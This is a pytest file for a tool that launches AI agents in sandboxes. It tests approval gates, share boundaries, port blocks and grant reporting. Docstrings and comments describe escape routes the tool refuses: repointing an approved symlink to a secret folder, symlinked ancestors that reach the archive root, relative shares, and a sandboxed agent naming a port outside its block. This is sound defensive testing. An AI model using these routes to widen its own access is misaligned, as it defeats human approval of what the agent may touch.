def test_moving_a_revoked_folder_keeps_it_revoked(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    operation: str,
    args: tuple[str, ...],
) -> None:
    """The store is keyed by absolute path, so the record used to stay behind.

    A folder whose `.access.toml` was deleted is `revoked` -- a refusal. A
    move left the record under the old path, so the next launch read `absent`
    and started on the default profile without asking.
    """
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").unlink()
    assert run(operation, *args, "--path", archive).exit_code == 0

    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "gone or unreadable" in result.output
    assert launches == []


def test_a_dry_run_does_not_move_a_revoked_folders_approval(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """A dry run writes nothing -- including the approval store."""
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").unlink()

    assert run("mv", "P0001", "Archive", "--dry-run", "--path", archive).exit_code == 0
    assert [item["folder"] for item in records("--path", archive)] == [str(folder.resolve())]
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "gone or unreadable" in result.output
    assert launches == []


def test_a_copy_does_not_inherit_the_folders_approval(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """A copy is a new thing with no approval of its own."""
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").unlink()

    assert run("cp", "P0001", "Archive", "--path", archive).exit_code == 0
    assert [item["folder"] for item in records("--path", archive)] == [str(folder.resolve())]
    assert plan("agent", "A0001", "--path", archive)["approval"] == "absent"
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "gone or unreadable" in result.output
    assert launches == []


@pytest.mark.parametrize("flag", ["--dry-run", "--json", "--quiet-global"])
def test_approve_never_writes_without_showing(
    archive: Path, folder: Path, user_config: Path, flag: str
) -> None:
    """Each of these used to record the approval; two of them silently."""
    access(folder, 'profile = "plain"\n')
    args = ["agent", "P0001", "--approve", "--path", archive]
    result = run("--quiet", *args) if flag == "--quiet-global" else run(*args, flag)
    assert result.exit_code == 2
    assert run("agent", "P0001", "--json", "--path", archive).exit_code == 2, "it approved anyway"


def test_approve_refuses_a_foreign_config(archive: Path, folder: Path, user_config: Path) -> None:
    """Recording a file that is not ours would copy a stranger's contents into the store."""
    access(folder, '[server]\nhost = "example.com"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 2


def test_the_approved_contents_are_shown_before_recording(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """Deleting _print_config from the approve path used to change nothing."""
    access(folder, 'profile = "plain"\nshare = ["P0002"]\n')
    out = run("agent", "P0001", "--approve", "--path", archive, input="y\n").output
    assert 'share = ["P0002"]' in out


def test_a_stale_refusal_names_what_changed(archive: Path, folder: Path, user_config: Path) -> None:
    """The old assertion was the word "changed", which a diff-free message also passes."""
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    access(folder, 'profile = "sharing"\n')
    out = run("agent", "P0001", "--path", archive).output
    assert '-profile = "plain"' in out
    assert '+profile = "sharing"' in out


def test_writable_shares_are_resolved_too(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """share_rw reaching argv unresolved survived -- the same bug class as share."""
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    access(folder, 'profile = "sharing"\nshare_rw = ["P0002"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0001", "--path", archive)
    assert str(beta.absolute()) in launches[0]["argv"]


def test_a_corrupt_agents_toml_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    user_config.write_text("this is not = = toml\n", encoding="utf-8")
    assert run("agent", "P0001", "--path", archive).exit_code == 2


def test_an_offloaded_share_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """An emptied tombstone directory looks like a folder whose contents you deleted."""
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    (beta / ".gwarchive-offload.json").write_text('{"offloaded_at": "2026-01-01T00:00:00"}\n')
    result = run("agent", "P0001", "--profile", "sharing", "--with", "P0002", "--path", archive)
    assert result.exit_code == 2
    assert "offloaded" in result.output


def test_a_corrupt_tombstone_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """is_offloaded reads it as NOT offloaded, so the agent launched where sync refuses."""
    (folder / ".gwarchive-offload.json").write_text("{ not json\n")
    assert run("agent", "P0001", "--path", archive).exit_code == 2


def test_a_numbered_folder_outside_a_category_is_not_a_folder(
    archive: Path, user_config: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The category half of the check, which the `Project/scratch` case never reached.

    `scratch` fails on the prefix alone, so dropping the category test changed
    nothing. A correctly-numbered name under a directory that is not a
    category exercises the other half.
    """
    rogue = archive / ".cache" / "P0001 Thing"
    rogue.mkdir(parents=True)
    monkeypatch.chdir(rogue)
    result = run("agent", "--path", archive)
    assert result.exit_code == 2
    assert "not inside an archive folder" in result.output


def test_an_unapproved_unreadable_config_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Bytes that do not decode must be `corrupt`, not `absent`.

    With a stored approval either reading refuses, one as `revoked` -- so the
    approved case cannot tell the two apart. With no approval, `absent` means
    the file is ignored and the default profile launches silently.
    """
    (folder / ".access.toml").write_bytes(b'profile = "\xff\xfe"\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert launches == []


# ---------------------------------------------------------------------------
# Three decisions that were open, now closed
# ---------------------------------------------------------------------------


def test_a_share_may_be_a_path_inside_the_archive(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Consistent with the folder selector, which already takes a path."""
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    run("agent", "P0001", "--profile", "sharing", "--with", str(beta), "--path", archive)
    assert str(beta.resolve()) in launches[0]["argv"]


def test_a_share_outside_the_archive_is_refused(
    archive: Path, folder: Path, user_config: Path, tmp_path: Path, launches: list[dict[str, Any]]
) -> None:
    """`--with /` would end the vocabulary quietly; the error says which rule broke."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    result = run("agent", "P0001", "--profile", "sharing", "--with", str(outside), "--path", archive)
    assert result.exit_code == 2
    assert "outside the archive" in result.output
    assert launches == []


def test_no_user_config_refuses_and_says_where_to_write_one(
    archive: Path,
    folder: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    launches: list[dict[str, Any]],
) -> None:
    """Refusing, not $SHELL: a shell where an agent was asked for reads as a broken launch."""
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "empty"))
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "agents.toml" in result.output
    assert launches == []


# ---------------------------------------------------------------------------
# `approvals`
#
# The store `agent` reads, from the outside. Its own command because
# agentconf's prune and forget must never run on the launch path: both clear
# the record that was about to refuse.
# ---------------------------------------------------------------------------


def records(*args: object) -> Any:
    """`approvals --json`, parsed."""
    result = run("approvals", *args, "--json")
    assert result.exit_code == 0, result.output
    return json.loads(result.stdout)


def test_approvals_lists_what_agent_approve_wrote(archive: Path, folder: Path, user_config: Path) -> None:
    assert records("--path", archive) == []
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")

    listed = records("--path", archive)
    assert [item["folder"] for item in listed] == [str(folder.resolve())]
    assert listed[0]["status"] == "live"
    assert listed[0]["approved_at"]
    assert listed[0]["prunable"] is False


def test_a_deleted_folder_is_gone_and_prunable(archive: Path, folder: Path, user_config: Path) -> None:
    """`gone` is the only prunable status, so it is the one worth pinning."""
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    shutil.rmtree(folder)

    listed = records("--path", archive)
    assert listed[0]["status"] == "gone"
    assert listed[0]["prunable"] is True


def test_a_deleted_config_is_revoked_and_is_not_prunable(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """A config that was approved and has since gone is a CHANGE, not a blank
    slate. Pruning it would make deleting the file the one edit needing no
    approval."""
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    (folder / ".access.toml").unlink()

    listed = records("--path", archive)
    assert listed[0]["status"] == "revoked"
    assert listed[0]["prunable"] is False

    assert records("--prune", "--path", archive) == []
    assert records("--path", archive)[0]["status"] == "revoked"  # still there


def test_prune_drops_only_the_gone_record(archive: Path, folder: Path, user_config: Path) -> None:
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    for place in (folder, beta):
        access(place, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0002", "--approve", "--path", archive, input="y\n")
    shutil.rmtree(beta)

    dropped = records("--prune", "--path", archive)
    assert [item["folder"] for item in dropped] == [str(beta.resolve())]
    assert [item["folder"] for item in records("--path", archive)] == [str(folder.resolve())]


def test_prune_dry_run_writes_nothing(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    shutil.rmtree(folder)

    dropped = records("--prune", "--dry-run", "--path", archive)
    assert [item["folder"] for item in dropped] == [str(folder.resolve())]
    assert all(item["dry_run"] for item in dropped)
    assert len(records("--path", archive)) == 1  # still recorded


def test_prune_refuses_an_empty_root(archive: Path, folder: Path, user_config: Path) -> None:
    """An unmounted volume looks, record by record, exactly like an archive
    whose every folder was deleted. On Linux it even leaves the mountpoint
    behind as an empty directory, so `is_dir()` alone waves it through."""
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")

    empty = archive.parent / "unmounted"
    empty.mkdir()
    result = run("approvals", "--prune", "--path", empty)
    assert result.exit_code == 2
    assert len(records("--path", archive)) == 1  # untouched


def test_forget_drops_one_record_whatever_its_status(archive: Path, folder: Path, user_config: Path) -> None:
    """The way out of `revoked`: yes, I deleted that config on purpose.
    Nothing else offers one, since prune will not touch it."""
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    (folder / ".access.toml").unlink()
    assert records("--path", archive)[0]["status"] == "revoked"

    payload = records("--forget", folder, "--path", archive)
    assert payload["forgotten"] is True
    assert records("--path", archive) == []


def test_forget_is_quiet_about_a_folder_it_has_no_record_for(archive: Path, user_config: Path) -> None:
    """Asking must not leave a store behind."""
    payload = records("--forget", archive / "Project" / "P0404 Nothing", "--path", archive)
    assert payload["forgotten"] is False
    assert not (Path(os.environ["XDG_STATE_HOME"]) / "gwarchive" / "agent-approvals.json").exists()


def test_forget_dry_run_keeps_the_record(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "plain"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")

    payload = records("--forget", folder, "--dry-run", "--path", archive)
    assert payload["forgotten"] is False and payload["dry_run"] is True
    assert len(records("--path", archive)) == 1


def test_forget_and_prune_together_are_refused(archive: Path, user_config: Path) -> None:
    """One names a record and the other finds them; together they would read
    as "forget this one, and also whatever else"."""
    result = run("approvals", "--forget", archive, "--prune", "--path", archive)
    assert result.exit_code == 2


def test_listing_does_not_require_an_archive(tmp_path: Path, user_config: Path) -> None:
    """The store lives outside the archive, so a record whose archive is
    unreachable is exactly what somebody would run this to look at."""
    result = run("approvals", "--path", tmp_path / "no-such-archive", "--json")
    assert result.exit_code == 0
    assert json.loads(result.stdout) == []


# ---------------------------------------------------------------------------
# The share boundary
#
# `--with /` is the thing this vocabulary exists to prevent, and the guard
# missed two ways of spelling it. A grant has to be one folder somebody can
# name and audit; these pin the three shapes that were not.
# ---------------------------------------------------------------------------


def test_the_archive_root_is_not_a_shareable_folder(archive: Path, folder: Path, user_config: Path) -> None:
    """`parts_below(root, root)` is `()` -- empty, falsy, and NOT None. The
    guard tested `is None`, so the root passed and granted everything."""
    result = run("agent", "P0001", "--profile", "sharing", "--with", str(archive), "--path", archive)
    assert result.exit_code == 2
    assert "not a folder in it" in result.output


def test_a_category_is_not_a_shareable_folder(archive: Path, folder: Path, user_config: Path) -> None:
    """Same hole one level down: `('Project',)` is also not None, and granting
    it hands over every project at once."""
    result = run(
        "agent", "P0001", "--profile", "sharing", "--with", str(archive / "Project"), "--path", archive
    )
    assert result.exit_code == 2
    assert "not a folder in it" in result.output


def test_a_relative_share_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """The sharper half, because it needs no flag: a folder's own .access.toml
    saying `share = ["."]` reads the same every time and approves to a stable
    digest, then grants whatever directory the command was run from."""
    result = run("agent", "P0001", "--profile", "sharing", "--with", ".", "--path", archive)
    assert result.exit_code == 2
    assert "depending on where the command was run" in result.output


def test_a_relative_share_in_a_folders_own_config_is_refused(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """Approving it once must not buy a different grant on every launch."""
    access(folder, 'profile = "sharing"\nshare = ["."]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    result = run("agent", "P0001", "--json", "--path", archive)
    assert result.exit_code == 2
    assert "depending on where the command was run" in result.output


def test_a_real_folder_is_still_shareable_by_path(archive: Path, folder: Path, user_config: Path) -> None:
    """The guard tightened around the three bad shapes, not around the good one."""
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    payload = plan("agent", "P0001", "--profile", "sharing", "--with", str(beta), "--path", archive)
    assert payload["shares"] == [str(beta.resolve())]


def test_a_share_path_typed_in_another_case_uses_the_on_disk_name(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """On APFS the typed spelling exists; the share must carry the real one."""
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    typed = beta.with_name(beta.name.upper())
    if not typed.exists():
        pytest.skip("case-sensitive filesystem")
    payload = plan("agent", "P0001", "--profile", "sharing", "--with", str(typed), "--path", archive)
    assert payload["shares"] == [str(beta.absolute())]


def test_a_share_inside_a_folder_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """A share of `data -> ../P0002 Beta` resolved to P0002 and approved as one.

    Repointing `data` at P0003 Secret left the text unchanged, so the approval
    still read `ok` and the agent got P0003 read-write without anyone agreeing
    to it. Two components, judged without following the link.
    """
    run("create", "P", "Beta", "--path", archive)
    run("create", "P", "Secret", "--path", archive)
    link = folder / "data"
    link.symlink_to("../P0002 Beta")
    access(folder, f'profile = "sharing"\nshare_rw = ["{link}"]\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    link.unlink()
    link.symlink_to("../P0003 Secret")
    result = run("agent", "P0001", "--json", "--path", archive)
    assert result.exit_code == 2
    assert "not a folder in it" in result.output
    assert launches == []


def test_a_share_behind_a_symlinked_ancestor_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """`P0001 Alpha/vendor -> <archive root>` made a share of P0002 read as a folder.

    parts_below matches by inode and stat follows symlinks, so the text named
    something three components inside P0001 while the inode walk landed on the
    archive root: `share_rw` reached the agent's argv as a folder nobody named,
    and the approval covered text the rule above calls a refusal.
    """
    run("create", "P", "Beta", "--path", archive)
    (folder / "vendor").symlink_to(archive.resolve())
    access(folder, f'profile = "sharing"\nshare_rw = ["{folder}/vendor/Project/P0002 Beta"]\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    result = run("agent", "P0001", "--json", "--path", archive)
    assert result.exit_code == 2
    assert "not a folder in it" in result.output
    assert launches == []


# ---------------------------------------------------------------------------
# Ports
#
# A folder may name loopback ports, because its tests bind ephemeral ones and
# no fixed list can predict them. What keeps that safe is the bound: the
# profile names a block and the folder picks inside it. On darwin the sandbox
# shares loopback with the host, so a folder free to name any port could name
# the one an unsandboxed agent is listening on.
# ---------------------------------------------------------------------------


def test_a_port_inside_the_block_reaches_argv(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "ported"\nports = [18000, 18001]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    payload = plan("agent", "P0001", "--path", archive)

    assert payload["ports"] == [18000, 18001]
    assert payload["argv"][1:] == ["--port", "18000", "--port", "18001"]


def test_a_port_outside_the_block_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    # 60217 is the shape of the real risk: a port an unsandboxed agent is
    # listening on, named by a file the sandboxed agent can write.
    access(folder, 'profile = "ported"\nports = [18000, 60217]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    result = run("agent", "P0001", "--json", "--path", archive)

    assert result.exit_code == 2
    assert "60217" in result.output
    assert "18000-18049" in result.output
    # Refused whole, not narrowed to the ports that did fit.
    assert '"ports"' not in result.stdout


def test_ports_need_the_profile_to_allow_them(archive: Path, folder: Path, user_config: Path) -> None:
    """Default-closed: a profile that says nothing allows no folder ports."""
    access(folder, 'profile = "sharing"\nports = [18000]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    result = run("agent", "P0001", "--json", "--path", archive)

    assert result.exit_code == 2
    assert "allow_folder_ports" in result.output


def test_changing_the_ports_needs_a_fresh_approval(archive: Path, folder: Path, user_config: Path) -> None:
    """Ports are a grant, so they travel with the rest of the approval gate."""
    access(folder, 'profile = "ported"\nports = [18000]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    access(folder, 'profile = "ported"\nports = [18000, 18001]\n')
    result = run("agent", "P0001", "--json", "--path", archive)

    assert result.exit_code != 0
    assert "approv" in result.output.lower()


def test_a_share_behind_a_symlinked_ancestor_is_refused_whatever_the_case(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """The ancestor test compared the category by string, and APFS folds case.

    `parts_below` handed back the canonical `Project` from below `vendor`, so
    only the lowercase `project` typed at the top of the path was ever
    different from a folder name, and the textual test never looked at it.
    Judged by inode, the ancestor is P0001 whichever way it is spelled.
    """
    if not (archive / "project").is_dir():
        pytest.skip("needs a case-insensitive filesystem")
    run("create", "P", "Beta", "--path", archive)
    (folder / "vendor").symlink_to(archive.resolve())
    spelled = archive / "project" / folder.name / "vendor" / "Project" / "P0002 Beta"
    result = run("agent", "P0001", "--profile", "sharing", "--with", str(spelled), "--path", archive)
    assert result.exit_code == 2
    assert "not a folder in it" in result.output
    assert launches == []


# ---------------------------------------------------------------------------
# Grants
#
# `profile = "omp-ops-nix"` is a label. What it hands over lives in whatever
# built the sandbox, and these are the tests that the label stops being the
# whole answer -- that `--show` says it, that `--json` carries it, and that a
# profile which cannot describe itself says so rather than looking bare.
# ---------------------------------------------------------------------------


def test_json_carries_the_grant(archive: Path, folder: Path, user_config: Path) -> None:
    """A standing grant and the slots a launch spends on it, in one payload."""
    payload = plan("agent", "P0001", "--profile", "granted", "--path", archive)
    grant = payload["grant"]

    assert grant["state"] == "ok"
    assert grant["sandbox"] == "test-sandbox"
    assert grant["store"] == "whole"
    assert grant["packages"] == ["git", "ripgrep"]
    assert grant["masked"] == ["$HOME/.omp/run"]
    assert grant["slots"] == {
        "read": {"used": 0, "total": 3},
        "write": {"used": 0, "total": 2},
        "ports": {"used": 0, "total": 4},
    }


def test_the_grants_json_holds_only_the_standing_half(archive: Path, folder: Path, user_config: Path) -> None:
    """What this launch spends is the payload's own `shares`, and only there.

    Emitting the share in both places would leave a consumer to guess which
    copy to believe. `slots` is where the two meet, because used-against-total
    is the fact neither list carries alone.
    """
    (archive / "Project" / "P0002 Second").mkdir(parents=True)
    payload = plan("agent", "P0001", "--profile", "granted", "--with", "P0002", "--path", archive)

    assert payload["shares"] == [str((archive / "Project" / "P0002 Second").absolute())]
    assert payload["grant"]["read"] == ["$HOME/.ssh/known_hosts"]
    assert payload["grant"]["slots"]["read"] == {"used": 1, "total": 3}


def test_a_profile_with_nothing_to_say_is_not_a_broken_one(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """`unset` is its own state.

    An unsandboxed profile has no grant to state, and that must read
    differently from one that promises a description and has lost it --
    otherwise the state that means "something is wrong" is the state every
    ordinary profile is in.
    """
    assert plan("agent", "P0001", "--path", archive)["grant"]["state"] == "unset"


def test_a_grants_file_that_is_gone_is_reported_not_swallowed(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """The launch still happens; the description failing is not the sandbox failing.

    But it is never silent. A profile pointing at a file it cannot read is
    worth hearing about at the moment it is used, not the next time somebody
    goes looking.
    """
    payload = plan("agent", "P0001", "--profile", "lost-grants", "--path", archive)

    assert payload["grant"]["state"] == "absent"
    assert payload["grant"]["path"].endswith("missing.toml")


def test_a_missing_grants_file_still_launches(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """The sandbox governs the launch; this file only talks about it."""
    result = run("agent", "P0001", "--profile", "lost-grants", "--path", archive)

    assert result.exit_code == 0, result.output
    assert len(launches) == 1
    assert "grant: unavailable" in result.output


def test_show_renders_the_grant(archive: Path, folder: Path, user_config: Path) -> None:
    """The whole point of the flag: the label stops being the answer."""
    (archive / "Project" / "P0002 Second").mkdir(parents=True)
    # Ports come from the folder, never the command line -- see the folder
    # half of agentconf. `--show` resolves without approving, which is the
    # state you are in when you most want to read this.
    access(folder, 'profile = "granted"\nports = [18001]\n')
    result = run("agent", "P0001", "--with", "P0002", "--show", "--path", archive)

    assert result.exit_code == 0, result.output
    assert "grant (test-sandbox):" in result.output
    assert "git, ripgrep" in result.output
    assert "$HOME/.omp/run" in result.output
    assert "ssh goes through your forwarded agent" in result.output
    assert "ports 1/4" in result.output


def test_show_marks_what_this_launch_filled(archive: Path, folder: Path, user_config: Path) -> None:
    """A slot's value is not part of the standing grant and must not read as one.

    The two halves answer different questions -- "what does this profile
    always hand over" and "what did I just add to it" -- and a reader who
    cannot tell them apart learns neither.
    """
    (archive / "Project" / "P0002 Second").mkdir(parents=True)
    result = run("agent", "P0001", "--profile", "granted", "--with", "P0002", "--show", "--path", archive)

    marked = [line for line in result.output.splitlines() if "this launch" in line]
    assert any("P0002 Second" in line for line in marked)
    assert not any("known_hosts" in line for line in marked)


def test_show_spells_out_what_a_whole_store_costs(archive: Path, folder: Path, user_config: Path) -> None:
    """`store = "whole"` is the most important fact about the grant.

    It is what `allowNix` does -- a path-by-path allowlist traded for all of
    /nix/store -- and its consequence is that the package list stops being a
    boundary. Rendered as the bare word `whole`, that would sit in the one
    place nobody reads.
    """
    result = run("agent", "P0001", "--profile", "granted", "--show", "--path", archive)

    assert "WHOLE of /nix/store" in result.output
    assert "stops bounding what can run" in result.output
    # Once, not twice: the block opens with the same sentence the one-line
    # summary carries, and printing both reads as a rendering bug.
    assert result.output.count("WHOLE of /nix/store") == 1


def test_show_counts_the_slots_against_their_ceiling(archive: Path, folder: Path, user_config: Path) -> None:
    """ "2 of 3" says whether one more `--with` will be refused."""
    (archive / "Project" / "P0002 Second").mkdir(parents=True)
    result = run("agent", "P0001", "--profile", "granted", "--with", "P0002", "--show", "--path", archive)

    assert "read 1/3" in result.output
    assert "write 0/2" in result.output


def test_a_plain_launch_names_the_store_exposure(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """One line, not the whole table -- but not nothing either.

    `--show` is where the full rendering lives, so a launch report stays
    short. "The whole of /nix/store" is not a detail, though, and it is the
    line that would have told you.
    """
    result = run("agent", "P0001", "--profile", "granted", "--path", archive)

    assert "grant: test-sandbox" in result.output
    assert "WHOLE of /nix/store" in result.output
    # The full rendering is --show's; a launch does not print the path lists.
    assert "$HOME/.omp/run" not in result.output


def test_a_profile_without_a_grant_adds_no_line(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Nothing to say reads as nothing said, not as an empty section."""
    result = run("agent", "P0001", "--path", archive)

    assert "grant" not in result.output
